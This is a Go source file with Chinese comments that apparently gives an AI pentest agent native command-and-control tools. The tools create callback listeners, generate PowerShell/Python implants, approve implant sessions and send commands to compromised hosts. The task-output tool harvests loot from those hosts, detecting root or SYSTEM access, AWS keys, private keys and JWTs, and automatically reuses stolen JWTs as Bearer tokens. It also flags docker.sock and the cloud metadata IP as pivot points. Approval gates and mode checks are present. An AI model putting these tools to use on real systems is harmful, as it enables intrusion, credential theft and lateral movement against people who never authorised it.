package agent

// 原生 C2 工具：脚本植入体（PowerShell/Python）的监听器、载荷、会话、审批、
// 任务与事件。公网 beacon 端点不在管理员 JWT 体系内；工具调用仍然受任务边界、
// 本机执行闸门与审计约束。
//
// 公开版审批边界（与内部版的差异）：植入体注册只落 pending；管理员/主 Agent
// 通过 c2_session_approve 显式放行，拒绝置终态。会话不审批就不能收任务
// （服务端 EnqueueTask 也拒绝 pending 会话，双保险）。

import (
	"context"
	"encoding/json"
	"fmt"
	"net"
	"net/url"
	"regexp"
	"strings"
	"sync"

	"github.com/Autumn-27/artex/db"
	actool "github.com/Autumn-27/norma/tool"
)

type NativeC2Store interface {
	C2CreateListener(ctx context.Context, taskID int64, name, bindHost, baseURL string, port int) (*db.C2Listener, error)
	C2StartListener(ctx context.Context, taskID, listenerID int64) error
	C2StopListener(ctx context.Context, taskID, listenerID int64) error
	C2GeneratePayload(ctx context.Context, taskID, listenerID int64, osName, format string, ttlMinutes int) (map[string]any, error)
	C2ListListeners(ctx context.Context, taskID int64) ([]db.C2Listener, error)
	C2ListSessions(ctx context.Context, taskID, listenerID int64) ([]db.C2Session, error)
	C2ApproveSession(ctx context.Context, taskID, sessionID int64) error
	C2RejectSession(ctx context.Context, taskID, sessionID int64) error
	C2EnqueueTask(ctx context.Context, taskID, sessionID int64, command string, requireApproval bool) (*db.C2Task, error)
	C2ListTasks(ctx context.Context, taskID, sessionID int64) ([]db.C2Task, error)
	C2ApproveTask(ctx context.Context, taskID, taskRowID int64, approve bool) error
	C2CancelTask(ctx context.Context, taskID, taskRowID int64) error
	C2ListEvents(ctx context.Context, taskID, listenerID int64) ([]db.C2Event, error)
}

var (
	nativeC2Mu sync.RWMutex
	nativeC2   NativeC2Store
	reC2JWT    = regexp.MustCompile(`^[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,}$`)
)

func SetNativeC2Store(s NativeC2Store) {
	nativeC2Mu.Lock()
	nativeC2 = s
	nativeC2Mu.Unlock()
}

func getNativeC2Store() NativeC2Store {
	nativeC2Mu.RLock()
	s := nativeC2
	nativeC2Mu.RUnlock()
	return s
}

func (t *ToolSet) c2nUnavailable() (actool.Result, bool) {
	if getNativeC2Store() == nil {
		return actool.Errorf("原生 C2 未启用（服务端未初始化）"), true
	}
	if t.taskID <= 0 {
		return actool.Errorf("该工具需要任务上下文"), true
	}
	return actool.Result{}, false
}

func (t *ToolSet) enforceC2ProgramGate(action string, mutating bool) (actool.Result, bool) {
	if t == nil || !mutating {
		return actool.Result{}, false
	}
	if t.dryRun || (t.programProfile != nil && t.programProfile.DryRun) {
		return toolError("【Dry-Run / Program Profile 拦截】dry-run 模式禁止执行原生 C2 操作: " + action), true
	}
	if t.EffectiveExploitationMode() == db.ExploitationModeMaximumDestructive {
		return actool.Result{}, false
	}
	if t.programProfile != nil && t.programProfile.ExploitationMode == db.ExploitationModeNonDestructive {
		return toolError("【测试模态拦截】non_destructive 模式禁止执行变更型原生 C2 操作: " + action + "；如需开启请切换至 maximum_destructive 模式"), true
	}
	if t.programProfile != nil && !t.isLabAuthorized() {
		return toolError("【Program Profile / RoE 拦截】未开启 maximum_destructive 或 PrivateLab 时，众测 ProgramProfile 模式下禁止执行原生 C2 操作: " + action), true
	}
	return actool.Result{}, false
}

func (t *ToolSet) c2ListenerCreate() actool.CoreTool {
	return writeTool("c2_listener_create",
		"创建一个原生 C2 HTTP 监听器（脚本植入体回连用）并立即启动。需要提供植入体可达的 base_url（反代/TLS 终止由你负责）与 1024-65535 的端口。监听器绑定本机端口属于能力边界变更；创建后生成载荷用 c2_payload。植入体上线后需人工审批（c2_session_approve）。",
		obj(map[string]any{
			"name":      str("监听器名称（可空）"),
			"bind_host": str("绑定地址，默认 127.0.0.1；需要目标直连时填 0.0.0.0"),
			"port":      intp("监听端口 1024-65535"),
			"base_url":  str("植入体回连的基地址，如 https://c2.example.com:8443（必填）"),
		}, "port", "base_url"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			if r, blocked := t.enforceC2ProgramGate("c2_listener_create", true); blocked {
				return r, nil
			}
			var a struct {
				Name     string `json:"name"`
				BindHost string `json:"bind_host"`
				Port     int    `json:"port"`
				BaseURL  string `json:"base_url"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}
			a.Name = strings.TrimSpace(a.Name)
			if len(a.Name) > 64 || strings.ContainsAny(a.Name, "\r\n\x00") {
				return actool.Errorf("name 长度须 <=64 且不能含控制字符"), nil
			}
			a.BindHost = strings.TrimSpace(a.BindHost)
			if a.BindHost != "" && a.BindHost != "localhost" && net.ParseIP(a.BindHost) == nil {
				return actool.Errorf("bind_host 必须是有效 IP 地址或 localhost"), nil
			}
			if a.Port < 1024 || a.Port > 65535 {
				return actool.Errorf("port 须在 1024-65535 之间"), nil
			}
			a.BaseURL = strings.TrimSpace(a.BaseURL)
			if strings.ContainsAny(a.BaseURL, " \t\r\n\x00") {
				return actool.Errorf("base_url 不能含空白或控制字符"), nil
			}
			u, uErr := url.Parse(a.BaseURL)
			if uErr != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
				return actool.Errorf("base_url 必须是有效的 http(s) 地址"), nil
			}
			l, err := getNativeC2Store().C2CreateListener(ctx, t.taskID, a.Name, a.BindHost, a.BaseURL, a.Port)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			b, _ := json.Marshal(l)
			return actool.Text(string(b)), nil
		})
}

func (t *ToolSet) c2ListenerStart() actool.CoreTool {
	return writeTool("c2_listener_start", "启动一个已存在但未运行的原生 C2 监听器。",
		obj(map[string]any{"listener_id": idp("监听器 id")}, "listener_id"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			if r, blocked := t.enforceC2ProgramGate("c2_listener_start", true); blocked {
				return r, nil
			}
			id := c2Pid(in, "listener_id")
			if id <= 0 {
				return actool.Errorf("listener_id 必填"), nil
			}
			if err := getNativeC2Store().C2StartListener(ctx, t.taskID, id); err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return actool.Text(fmt.Sprintf("监听器 %d 已启动", id)), nil
		})
}

func (t *ToolSet) c2ListenerStop() actool.CoreTool {
	return writeTool("c2_listener_stop", "停止一个原生 C2 监听器；已上线会话标记 offline，历史保留。",
		obj(map[string]any{"listener_id": idp("监听器 id")}, "listener_id"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			id := c2Pid(in, "listener_id")
			if id <= 0 {
				return actool.Errorf("listener_id 必填"), nil
			}
			if err := getNativeC2Store().C2StopListener(ctx, t.taskID, id); err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return actool.Text(fmt.Sprintf("监听器 %d 已停止", id)), nil
		})
}

func (t *ToolSet) c2Payload() actool.CoreTool {
	return writeTool("c2_payload",
		"为一个原生 C2 HTTP 监听器生成脚本植入体（Windows 用 PowerShell 7；Linux 用 Python，需 cryptography）。返回脚本正文与过期时间；脚本含 bootstrap secret，只返回一次，也不要把脚本内容写进日志或审计。生成后由你用 Bash/文件投递到目标并启动。",
		obj(map[string]any{
			"listener_id": idp("监听器 id"),
			"os":          str("目标系统：windows / linux（决定脚本类型）"),
			"format":      str("可选 format：python（默认，跨平台）或 powershell（Windows 优先）"),
			"ttl_minutes": intp("载荷有效期（分钟），默认 1440，最大 43200"),
		}, "listener_id", "os"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			var a struct {
				ListenerID json.RawMessage `json:"listener_id"`
				OS         string          `json:"os"`
				Format     string          `json:"format"`
				TTLMinutes int             `json:"ttl_minutes"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}
			id := pid(a.ListenerID)
			if id <= 0 {
				return actool.Errorf("listener_id 必填"), nil
			}
			osNorm := strings.ToLower(strings.TrimSpace(a.OS))
			switch osNorm {
			case "windows", "win", "linux", "unix", "macos", "darwin":
			default:
				return toolErrorf("不支持的目标 OS %q（仅允许 windows / linux）", a.OS), nil
			}
			fmtNorm := strings.ToLower(strings.TrimSpace(a.Format))
			switch fmtNorm {
			case "", "python", "powershell":
			default:
				return toolErrorf("不支持的 format %q（仅允许 python 或 powershell）", a.Format), nil
			}
			if a.TTLMinutes < 0 || a.TTLMinutes > 43200 {
				return actool.Errorf("ttl_minutes 须在 0..43200 之间"), nil
			}
			out, err := getNativeC2Store().C2GeneratePayload(ctx, t.taskID, id, osNorm, fmtNorm, a.TTLMinutes)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return jsonResult(out)
		})
}

func (t *ToolSet) c2Sessions() actool.CoreTool {
	return readTool("c2_sessions", "列出一个监听器（或本任务全部）的原生 C2 会话：主机/用户/OS/最后心跳/状态（pending=待审批）。",
		obj(map[string]any{"listener_id": idp("可选：只看某个监听器的会话")}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			rows, err := getNativeC2Store().C2ListSessions(ctx, t.taskID, c2Pid(in, "listener_id"))
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return jsonResult(map[string]any{"sessions": rows})
		})
}

// c2SessionApprove 批准/拒绝一条待审批植入体会话（公开版审批边界）。
func (t *ToolSet) c2SessionApprove() actool.CoreTool {
	return writeTool("c2_session_approve",
		"批准或拒绝一条待审批（pending）的原生 C2 植入体会话。批准后才能对它下发任务；拒绝是终态（会话密钥被丢弃，植入体重新注册会再生成一条新的待审批记录）。只对确认在授权范围内的主机批准。",
		obj(map[string]any{
			"session_id": idp("C2 会话 id（c2_sessions 返回的 id）"),
			"approve":    map[string]any{"type": "boolean", "description": "true=批准上线，false=拒绝（终态）"},
		}, "session_id", "approve"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			var a struct {
				SessionID json.RawMessage `json:"session_id"`
				Approve   bool            `json:"approve"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}
			if r, blocked := t.enforceC2ProgramGate("c2_session_approve", a.Approve); blocked {
				return r, nil
			}
			id := pid(a.SessionID)
			if id <= 0 {
				return actool.Errorf("session_id 必填"), nil
			}
			c2Store := getNativeC2Store()
			if a.Approve {
				if err := c2Store.C2ApproveSession(ctx, t.taskID, id); err != nil {
					return actool.Errorf(err.Error()), nil
				}
				var matched *db.C2Session
				if rows, lerr := c2Store.C2ListSessions(ctx, t.taskID, 0); lerr == nil {
					for i := range rows {
						if rows[i].ID == id {
							matched = &rows[i]
							break
						}
					}
				}
				host, user, osName, sessUUID := "", "", "", ""
				if matched != nil {
					host, user, osName, sessUUID = matched.Host, matched.Username, matched.OS, matched.SessionID
				}
				prim, nextIntentID := RecordApprovedC2SessionAndChain(t.taskID, id, sessUUID, host, user, osName, t.ts, t.as, t.ps, t.notify)
				return jsonResult(map[string]any{
					"ok":                 true,
					"status":             "online",
					"session_id":         id,
					"primitive_id":       prim.ID,
					"primitive_class":    prim.Class,
					"next_hop_intent_id": nextIntentID,
					"message":            fmt.Sprintf("会话 %d 已批准上线，已自动登记 CODE_EXECUTION 原语并推入下一跳利用链", id),
				})
			}
			if err := c2Store.C2RejectSession(ctx, t.taskID, id); err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return actool.Text(fmt.Sprintf("会话 %d 已拒绝（终态）", id)), nil
		})
}

func (t *ToolSet) c2Task() actool.CoreTool {
	return writeTool("c2_task",
		"向一条【已批准在线】的原生 C2 会话下发命令。默认立即下发；require_approval=true 时任务进入待审批，必须由人或 c2_task_approve 放行。pending（未审批）会话不能下发。命令与输出写审计。",
		obj(map[string]any{
			"session_id":       idp("C2 会话 id（c2_sessions 返回的 id，不是 session_id 字符串）"),
			"command":          str("要执行的命令"),
			"require_approval": map[string]any{"type": "boolean", "description": "true=等待审批后再下发"},
		}, "session_id", "command"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			if r, blocked := t.enforceC2ProgramGate("c2_task", true); blocked {
				return r, nil
			}
			var a struct {
				SessionID       json.RawMessage `json:"session_id"`
				Command         string          `json:"command"`
				RequireApproval bool            `json:"require_approval"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}
			sid := pid(a.SessionID)
			if sid <= 0 || strings.TrimSpace(a.Command) == "" || strings.ContainsRune(a.Command, '\x00') {
				return actool.Errorf("session_id 与合法 command 必填"), nil
			}
			task, err := getNativeC2Store().C2EnqueueTask(ctx, t.taskID, sid, a.Command, a.RequireApproval)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return jsonResult(task)
		})
}

func (t *ToolSet) c2Tasks() actool.CoreTool {
	return readTool("c2_tasks", "查看一条原生 C2 会话的任务历史（状态/审批/输出）。",
		obj(map[string]any{"session_id": idp("C2 会话 id")}, "session_id"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			rows, err := getNativeC2Store().C2ListTasks(ctx, t.taskID, c2Pid(in, "session_id"))
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			for _, row := range rows {
				outTxt := strings.TrimSpace(row.Output)
				if outTxt == "" {
					continue
				}
				low := strings.ToLower(outTxt)
				if strings.Contains(low, "uid=0(") || strings.Contains(low, "nt authority\\system") || strings.Contains(low, "domain admins") {
					t.persistPrimitive(0, Primitive{
						Class:      ClassPrivEsc,
						Name:       fmt.Sprintf("C2 Privileged Context (session=%d task=%d)", row.SessionID, row.ID),
						Confidence: "verified",
						SourceNode: t.ownerNode,
						Yields:     []Capability{{Type: "PRIVILEGE", Key: "ROOT_OR_SYSTEM", Value: fmt.Sprintf("session:%d", row.SessionID)}},
						Context:    map[string]any{"c2_session_id": row.SessionID, "c2_task_id": row.ID, "command": row.Command},
					}, true)
				}
				if strings.Contains(outTxt, "AKIA") || strings.Contains(outTxt, "ASIA") || strings.Contains(outTxt, "PRIVATE KEY-----") || strings.Contains(outTxt, "eyJ") {
					t.persistPrimitive(0, Primitive{
						Class:      ClassCredentialReuse,
						Name:       fmt.Sprintf("C2 Credential Artifact (session=%d task=%d)", row.SessionID, row.ID),
						Confidence: "verified",
						SourceNode: t.ownerNode,
						Yields:     []Capability{{Type: "CREDENTIAL", Key: "C2_LOOT", Value: fmt.Sprintf("task:%d", row.ID)}},
						Context:    map[string]any{"c2_session_id": row.SessionID, "c2_task_id": row.ID, "command": row.Command},
					}, true)
					if rt := t.CRSRuntime(); rt != nil {
						seenTok := make(map[string]bool)
						var latestTok string
						for _, rawTok := range strings.Fields(outTxt) {
							tok := strings.Trim(rawTok, `"'.,;:()[]{}<>`)
							if !strings.HasPrefix(tok, "eyJ") || strings.ContainsAny(tok, "\r\n\x00") || !reC2JWT.MatchString(tok) || seenTok[tok] {
								continue
							}
							seenTok[tok] = true
							latestTok = tok
							rt.RecordAuthArtifact(CRSAuthArtifact{Kind: "jwt", PrincipalTier: "c2_loot", Header: "Authorization", Value: "Bearer " + tok})
						}
						if latestTok != "" && t.taskID > 0 {
							UpdateTaskSessionAuth(t.taskID, "default", map[string]string{"Authorization": "Bearer " + latestTok}, nil)
						}
					}
				}
				if strings.Contains(low, "docker.sock") || strings.Contains(low, "169.254.169.254") {
					t.persistPrimitive(0, Primitive{
						Class:      ClassLateralMovement,
						Name:       fmt.Sprintf("C2 Pivot Surface (session=%d task=%d)", row.SessionID, row.ID),
						Confidence: "observed",
						SourceNode: t.ownerNode,
						Yields:     []Capability{{Type: "LATERAL", Key: "HOST_PIVOT_SURFACE", Value: row.Command}},
						Context:    map[string]any{"c2_session_id": row.SessionID, "c2_task_id": row.ID, "command": row.Command},
					}, true)
				}
			}
			return jsonResult(map[string]any{"tasks": rows})
		})
}

func (t *ToolSet) c2TaskApprove() actool.CoreTool {
	return writeTool("c2_task_approve", "批准或拒绝一条待审批的原生 C2 任务。",
		obj(map[string]any{
			"task_id": idp("任务行 id"),
			"approve": map[string]any{"type": "boolean", "description": "true=批准，false=拒绝"},
		}, "task_id", "approve"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			var a struct {
				TaskID  json.RawMessage `json:"task_id"`
				Approve bool            `json:"approve"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}
			if r, blocked := t.enforceC2ProgramGate("c2_task_approve", a.Approve); blocked {
				return r, nil
			}
			id := pid(a.TaskID)
			if id <= 0 {
				return actool.Errorf("task_id 必填"), nil
			}
			if err := getNativeC2Store().C2ApproveTask(ctx, t.taskID, id, a.Approve); err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return actool.Text(fmt.Sprintf("任务 %d 审批状态已更新", id)), nil
		})
}

func (t *ToolSet) c2TaskCancel() actool.CoreTool {
	return writeTool("c2_task_cancel", "取消一条尚未完成的原生 C2 任务。",
		obj(map[string]any{"task_id": idp("任务行 id")}, "task_id"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			id := c2Pid(in, "task_id")
			if id <= 0 {
				return actool.Errorf("task_id 必填"), nil
			}
			if err := getNativeC2Store().C2CancelTask(ctx, t.taskID, id); err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return actool.Text(fmt.Sprintf("任务 %d 已取消", id)), nil
		})
}

func (t *ToolSet) c2Events() actool.CoreTool {
	return readTool("c2_events", "查看原生 C2 事件（启动/停止/上线/任务/审批/错误）。",
		obj(map[string]any{"listener_id": idp("可选：只看某个监听器")}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if r, bad := t.c2nUnavailable(); bad {
				return r, nil
			}
			rows, err := getNativeC2Store().C2ListEvents(ctx, t.taskID, c2Pid(in, "listener_id"))
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			return jsonResult(map[string]any{"events": rows})
		})
}

// NativeC2Tools is the shared native-C2 tool slice.
func (t *ToolSet) NativeC2Tools() []actool.CoreTool {
	return []actool.CoreTool{
		t.c2ListenerCreate(), t.c2ListenerStart(), t.c2ListenerStop(), t.c2Payload(),
		t.c2Sessions(), t.c2SessionApprove(), t.c2Task(), t.c2Tasks(), t.c2TaskApprove(), t.c2TaskCancel(), t.c2Events(),
	}
}

// c2Pid parses an optional id field from a raw tool input.
func c2Pid(in json.RawMessage, key string) int64 {
	var m map[string]json.RawMessage
	if json.Unmarshal(in, &m) != nil {
		return 0
	}
	raw, ok := m[key]
	if !ok {
		return 0
	}
	return pid(raw)
}
